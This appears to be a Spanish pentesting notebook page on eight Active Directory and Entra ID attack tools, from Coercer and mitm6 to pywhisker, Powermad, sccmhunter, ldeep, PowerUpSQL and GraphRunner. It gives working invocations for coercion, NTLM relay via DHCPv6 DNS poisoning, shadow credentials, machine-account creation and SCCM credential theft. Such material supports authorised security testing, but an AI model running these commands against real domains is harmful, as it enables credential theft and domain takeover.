---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Explotacion
  - Tipo/Arsenal
Descripción: "Las herramientas de AD que el catálogo solo nombra: qué hacen que ninguna otra haga, la invocación real y el fallo que te cuesta la tarde"
Fecha de actualización: 2026-12-31
Nota previa: "[[67 - Arsenal de herramientas AD]]"
Nota siguiente: "[[68 - OPSEC en AD - el modelo de detección y el mindset]]"
Area: "[[AD Defensa y arsenal.base|Defensa y arsenal]]"
---

<mark style="background: #ADCCFFA6;">Una herramienta que no sabes invocar no está en tu arsenal: está en tu lista de deseos</mark>. [[67 - Arsenal de herramientas AD|El catálogo]] enruta a las que tienen set propio; esta nota cubre las que allí solo aparecen como una línea. Para cada una: **qué hace que ninguna otra haga**, la invocación tal y como la documenta el proyecto, y el fallo concreto que hace perder una tarde.

# Coercer — coerción, pero las doce de golpe

Lo que no hace otra: `Coercer` no implementa *un* método de coerción, implementa **doce**, y los separa en tres modos que responden a tres preguntas distintas.

| Modo | La pregunta que responde |
| --- | --- |
| `scan` | ¿Qué *pipes* están accesibles en este objetivo? |
| `fuzz` | ¿Cuál de los doce métodos responde, probando todas las combinaciones? |
| `coerce` | Dispara el que ya sabes que funciona, contra tu listener |

```shell-session
$ ./Coercer.py scan   -u 'Administrator' -p 'Admin123!' --target 192.168.1.46
$ ./Coercer.py fuzz   -u 'Administrator' -p 'Admin123!' --target 192.168.1.46 --only-known-exploit-paths
$ ./Coercer.py coerce -u 'Administrator' -p 'Admin123!' --target 192.168.1.46 --listener-ip 192.168.1.17
```

<mark style="background: #FFB8EBA6;">El detalle que lo hace fiable</mark>: genera una **ruta UNC aleatoria en cada intento**. Suena cosmético y no lo es — Windows cachea los intentos UNC fallidos, así que repetir la misma ruta devuelve el fallo cacheado y te hace concluir que el método no funciona cuando sí funcionaba. Es la razón por la que un PetitPotam «que no va» a veces va a la segunda herramienta.

`scan` y `fuzz` listan pipes **autenticados y sin autenticar**, lo que te dice de paso si necesitabas credenciales. Exporta a JSON, XLSX y SQLite (`--export-json`, `--export-xlsx`, `--export-sqlite`): el XLSX va directo al anexo del informe. Nota de sintaxis: la ayuda declara `-t/--target-ip`; `--target` funciona porque argparse admite abreviaturas, no porque sea una opción propia.

> [!warning]+ `coerce` no es `scan` con otro nombre
> El modo `coerce` **no acepta** `-i/--interface` ni `-I/--ip-address` ni los flags de exportación: su listener se indica con `-l/--listener-ip` y nada más. Copiar la línea de `scan` y cambiar el verbo falla.

Contexto y métodos uno a uno en [[22 - Coerción de autenticación]].

# mitm6 — secuestrar DNS por la puerta que nadie cerró

Lo que no hace otra: no es un MITM general pese al nombre. Hace **una cosa**: se anuncia como servidor DNS por DHCPv6 —IPv6 está activo por defecto y casi nunca administrado— y a partir de ahí responde **selectivamente** a consultas DNS. El objetivo real es alimentar a `ntlmrelayx`.

```shell-session
$ sudo mitm6 -d inlanefreight.local
$ sudo ntlmrelayx.py -6 -t ldaps://dc01.inlanefreight.local -wh fakewpad.inlanefreight.local
```

Tres cosas que la documentación avisa y se ignoran:

- **`-d` es una lista blanca con coincidencia de cadena simple**, no un dominio exacto: `-d wpad` casa con `wpad.corpdomain.com`. Útil, y también una forma fácil de envenenar más de lo que pretendías.
- <mark style="background: #FF5582A6;">La lista negra gana a la blanca</mark>. Si un nombre aparece en ambas, no se responde.
- **`-6` en `ntlmrelayx` no es opcional**, y `mitm6` necesita root (captura cruda vía Scapy).

El flag `-m` lo describe el propio autor como *«probably breaks stuff»*. En un cliente, eso basta para no tocarlo.

> [!danger]+ Esto es ruidoso y es invasivo
> Estás repartiendo configuración de red a todo el segmento. Acota con `-d` al dominio del scope, documenta la ventana en la que lo corriste, y no lo dejes corriendo desatendido: cuando lo paras, los clientes tardan en soltar la configuración IPv6 que les diste.

# pywhisker — shadow credentials desde Linux

Lo que no hace otra: escribe `msDS-KeyCredentialLink` en la víctima, de modo que puedes autenticarte **como ella** con un certificado que tú generas. Convierte un `GenericWrite` en credencial persistente sin tocar su contraseña.

```shell-session
$ python3 pywhisker.py -d "domain.local" -u "user1" -p "complexpassword" \
      --target "user2" --action "add" --filename test1
```

`--action` admite `list`, `add`, `spray`, `remove`, `clear`, `info`, `export` e `import`. `-e PEM` exporta en PEM en lugar del PFX por defecto, y `--use-schannel` permite *pass-the-cert*.

<mark style="background: #FF5582A6;">Los prerrequisitos son donde falla, y el mensaje de error no lo dice</mark>:

| Requisito | Si falta |
| --- | --- |
| Nivel funcional de dominio **2016 o superior** | no hay atributo que escribir |
| Un DC **2016+** | no valida la clave |
| El DC tiene **certificado propio** (AD CS o equivalente) | <mark style="background: #FFB86CA6;">`KDC_ERR_PADATA_TYPE_NOSUPP`</mark> |
| Escritura sobre `msDS-KeyCredentialLink` de la víctima | acceso denegado |

Ese `KDC_ERR_PADATA_TYPE_NOSUPP` es la pista entera: **no es tu ataque, es que el DC no tiene certificado**. Y dos asimetrías que conviene saber antes de elegir víctima: un **usuario no puede editar su propio** atributo, mientras que una **cuenta de máquina sí** — pero solo para *añadir* cuando no hay ninguna. El desfase horario también rompe la autenticación resultante.

# Powermad — la cuenta de máquina que te regala el dominio

Lo que no hace otra: crea una cuenta de máquina **por una petición LDAP add directa al DC**, sin unir ningún equipo al dominio. Es el primer paso de RBCD y de media docena de cadenas más.

```powershell
New-MachineAccount -MachineAccount test
runas /netonly /user:domain\test$ powershell
```

<mark style="background: #ADCCFFA6;">Funciona porque `ms-DS-MachineAccountQuota` vale **10** por defecto</mark>: cualquier usuario del dominio puede crear diez cuentas de máquina. No es un bug, es el valor de fábrica, y sigue ahí en la mayoría de dominios. La herramienta pone `userAccountControl = 4096` y los SPN por ti.

Dos límites: la cuenta creada **no tiene logon local**, así que se usa con `runas /netonly` o desde Linux con sus credenciales; y **borrarla requiere credenciales privilegiadas** (`Remove-MachineAccount`), así que no cuentes con limpiarla tú al terminar — decláralo en el informe como artefacto a eliminar. La cadena completa, en [[37 - Delegación basada en recursos (RBCD)]].

# sccmhunter — SCCM es un segundo Tier 0 y nadie lo trata así

Lo que no hace otra: encadena descubrimiento LDAP, perfilado por SMB/HTTP y abuso de los roles de SCCM en una sola herramienta, en cuatro módulos que se corren en ese orden.

```shell-session
$ python3 sccmhunter.py find  -u 'lowpriv' -p 'P@ssw0rd' -d internal.lab -dc-ip 10.10.100.100
$ python3 sccmhunter.py smb   -u administrator -p P@ssw0rd -d internal.lab -dc-ip 10.10.100.100 -save
$ python3 sccmhunter.py http  -u administrator -p P@ssw0rd -d internal.lab -dc-ip 10.10.100.100 -auto
$ python3 sccmhunter.py admin -u administrator -p P@ssw0rd -ip 10.10.100.9
```

- `find` busca la DACL del contenedor `System Management`, los *Management Points* y cadenas SCCM/MECM en LDAP. Solo necesita credenciales de dominio válidas.
- `smb` perfila los roles del sitio y el estado de **SMB signing** — que es lo que decide si el relay posterior es viable. Con `-save` baja los ficheros de PXE.
- `http` recupera las **credenciales NAA** (*Network Access Account*), el premio gordo: una cuenta de dominio guardada en los clientes.
- `admin` abre una shell interactiva contra el AdminService del SMS Provider.

> [!warning]+ El dato que ya invalida medio material publicado
> La documentación del proyecto indica que la autenticación **NTLM está bloqueada en las versiones 2509 y posteriores** para el módulo `admin`: hay que ir por Kerberos, preferiblemente con un TGS obtenido aparte (`getST.py`). Si `admin` falla contra un SCCM moderno, el problema es ese y no tus credenciales. Además, `http` requiere poder **añadir una cuenta de máquina** (de vuelta a `Powermad`) o tener credenciales de máquina.

Contexto en [[54 - SCCM y MECM en Active Directory]].

# ldeep — el que sigue sirviendo cuando ya no tienes red

Lo que no hace otra: el **modo caché**. `ldeep` vuelca el directorio a JSON y luego consulta **ese volcado, sin tocar la red**.

```shell-session
$ ldeep ldap -u Administrator -p 'password' -d winlab -s ldap://10.0.0.1 all backup/winlab
$ ldeep cache -d backup -p winlab users
$ ldeep protections
```

El primer comando escribe `.lst` y `.json`; el segundo responde desde disco. <mark style="background: #8000E1A6;">Operativamente eso significa una sola ráfaga de LDAP ruidosa y después todo el análisis en silencio</mark>, en vez de cien consultas que dibujan un patrón en la telemetría del DC. `ldeep protections` revisa la postura de seguridad del propio LDAP. Si vas por Kerberos necesitas dependencias nativas (`libkrb5-dev`, `krb5-config`, `gcc`, `python3-dev`), `/etc/krb5.conf` y `$KRB5NAME`; y `--throttle` añade retardo cuando quieres bajar el perfil. El *bind* simple viaja **en claro** sobre LDAP: usa LDAPS o Kerberos. Comparativa con el resto en [[20 - Arsenal de enumeración LDAP]].

# PowerUpSQL — del primer SQL al dominio vecino

Lo que no hace otra: **recorrer enlaces de servidor de forma recursiva**. Un enlace lleva a otra instancia, a veces con más privilegio y a veces en otro dominio, y el recorrido manual es inviable.

```powershell
Get-SQLInstanceDomain -Verbose
Get-SqlServerLinkCrawl -Verbose -Instance SQLSERVER1\Instance1
Get-SqlServerLinkCrawl -Verbose -Instance SQLSERVER1\Instance1 -Query "select name from master..sysdatabases"
```

`Get-SQLInstanceDomain` encuentra instancias por SPN en todo el dominio sin escanear puertos. Para descubrimiento local o por red: `Get-SQLInstanceLocal`, `Get-SQLInstanceBroadcast`, `Get-SQLInstanceScanUDPThreaded`.

> [!warning]+ Dos avisos sobre esta herramienta
> El *cheat sheet* oficial lista el crawler con **dos nombres distintos** (`Get-SqlServerLinkCrawl` y `Get-SQLCrawl`): comprueba cuál exporta tu versión con `Get-Command -Module PowerUpSQL` antes de pelearte con un «comando no reconocido». Y esa página del wiki no se edita desde **enero de 2023** — el código sí se mantiene, pero trata los ejemplos como orientativos. Las funciones autentican como **tu usuario de dominio actual** salvo que pases credenciales; para otras, `runas /netonly`.

Encadenado completo en [[53 - MSSQL en Active Directory]].

# GraphRunner — post-explotación de Entra ID sin dependencias

Lo que no hace otra: cubre Graph entero desde PowerShell **sin dependencias de terceros**, lo que importa cuando estás en un equipo que no te deja instalar módulos.

```powershell
Import-Module .\GraphRunner.ps1
Get-GraphTokens
Invoke-GraphRecon -Tokens $tokens -PermissionEnum
```

Casi todo lo demás consume los tokens de `Get-GraphTokens`. Los módulos que más rinden en recon: `Invoke-DumpCAPS` (políticas de acceso condicional), `Get-UpdatableGroups` (<mark style="background: #FF5582A6;">grupos que **tú** puedes modificar</mark> — escalada directa), `Find-PermissiveCalendars`, `Invoke-GraphOpenInboxFinder` y `Get-SharePointSiteURLs`. Dos requisitos de permiso que explican fallos: `Check-FrontDoorWAF` necesita *scope* de Azure Management, y el buscador de buzones abiertos necesita `Mail.Read.Shared` o `Mail.ReadWrite.Shared`.

Encaja detrás de [[77 - El Primary Refresh Token]] y de [[77b - FOCI - la familia de client IDs]]: FOCI te da el token del cliente adecuado, GraphRunner lo gasta.

> [!info]+ Fuentes y estado
> Invocaciones y requisitos citados de los repositorios oficiales, consultados el **2026-12-31**: [Coercer](https://github.com/p0dalirius/Coercer) (y su documentación de modos), [mitm6](https://github.com/dirkjanm/mitm6), [pywhisker](https://github.com/ShutdownRepo/pywhisker), [Powermad](https://github.com/Kevin-Robertson/Powermad), [sccmhunter](https://github.com/garrettfoster13/sccmhunter) (wiki de módulos), [ldeep](https://github.com/franc-pentest/ldeep), [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) (*cheat sheet*) y [GraphRunner](https://github.com/dafthack/GraphRunner). <mark style="background: #FFB8EBA6;">Ninguno de los ocho publica *releases* etiquetadas</mark>: el indicador de vida es el historial de commits, no una versión. Por eso aquí no se citan números de versión — citarlos sería inventarlos.
